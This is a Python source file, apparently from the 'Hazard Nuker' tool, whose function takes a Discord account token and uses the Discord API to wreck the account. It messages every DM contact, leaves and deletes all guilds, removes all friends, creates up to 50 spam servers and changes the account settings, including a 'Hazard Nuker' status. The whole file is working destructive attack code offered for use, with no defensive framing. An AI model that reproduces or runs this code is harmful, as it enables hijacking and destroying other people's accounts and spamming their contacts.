# Hazard Account Nuke - Simplified for API usage
import requests
import random
from itertools import cycle
from util.plugins.common import getheaders

def Hazard_Nuke(token, Server_Name, message_Content):
    """Nuke Discord account"""
    results = {
        'messages_sent': 0,
        'guilds_left': 0,
        'guilds_deleted': 0,
        'friends_removed': 0,
        'servers_created': 0,
        'errors': []
    }
    
    headers = {'Authorization': token}
    
    # Send DM to all friends
    try:
        channelIds = requests.get("https://discord.com/api/v9/users/@me/channels", headers=getheaders(token)).json()
        for channel in channelIds:
            try:
                requests.post(
                    f'https://discord.com/api/v9/channels/{channel["id"]}/messages',
                    headers=headers,
                    json={"content": message_Content}
                )
                results['messages_sent'] += 1
            except Exception as e:
                results['errors'].append(str(e))
    except Exception as e:
        results['errors'].append(f"DM error: {e}")
    
    # Leave and delete guilds
    try:
        guildsIds = requests.get("https://discord.com/api/v8/users/@me/guilds", headers=getheaders(token)).json()
        for guild in guildsIds:
            try:
                # Try to leave
                resp = requests.delete(
                    f'https://discord.com/api/v8/users/@me/guilds/{guild["id"]}',
                    headers={'Authorization': token}
                )
                if resp.status_code == 204:
                    results['guilds_left'] += 1
            except Exception as e:
                results['errors'].append(str(e))

        for guild in guildsIds:
            try:
                # Try to delete
                resp = requests.delete(
                    f'https://discord.com/api/v8/guilds/{guild["id"]}',
                    headers={'Authorization': token}
                )
                if resp.status_code == 204:
                    results['guilds_deleted'] += 1
            except Exception as e:
                results['errors'].append(str(e))
    except Exception as e:
        results['errors'].append(f"Guild error: {e}")
    
    # Remove all friends
    try:
        friendIds = requests.get(
            "https://discord.com/api/v9/users/@me/relationships",
            headers=getheaders(token)
        ).json()
        for friend in friendIds:
            try:
                resp = requests.delete(
                    f'https://discord.com/api/v9/users/@me/relationships/{friend["id"]}',
                    headers=getheaders(token)
                )
                if resp.status_code == 204:
                    results['friends_removed'] += 1
            except Exception as e:
                results['errors'].append(str(e))
    except Exception as e:
        results['errors'].append(f"Friends error: {e}")
    
    # Create spam servers
    try:
        for i in range(min(100, 50)):  # Limit to 50 for safety
            try:
                payload = {'name': f'{Server_Name}', 'region': 'europe', 'icon': None, 'channels': None}
                resp = requests.post(
                    'https://discord.com/api/v7/guilds',
                    headers=getheaders(token),
                    json=payload
                )
                if resp.status_code in [200, 201]:
                    results['servers_created'] += 1
            except Exception as e:
                results['errors'].append(str(e))
    except Exception as e:
        results['errors'].append(f"Server creation error: {e}")
    
    # Change settings
    try:
        requests.delete(
            "https://discord.com/api/v8/hypesquad/online",
            headers=getheaders(token)
        )
        setting = {
            'theme': "light",
            'locale': "ja",
            'message_display_compact': False,
            'inline_embed_media': False,
            'inline_attachment_media': False,
            'gif_auto_play': False,
            'render_embeds': False,
            'render_reactions': False,
            'animate_emoji': False,
            'convert_emoticons': False,
            'enable_tts_command': False,
            'explicit_content_filter': '0',
            "custom_status": {"text": "Hazard Nuker"},
            'status': "idle"
        }
        requests.patch(
            "https://discord.com/api/v7/users/@me/settings",
            headers=getheaders(token),
            json=setting
        )
    except Exception as e:
        results['errors'].append(f"Settings error: {e}")
    
    return results
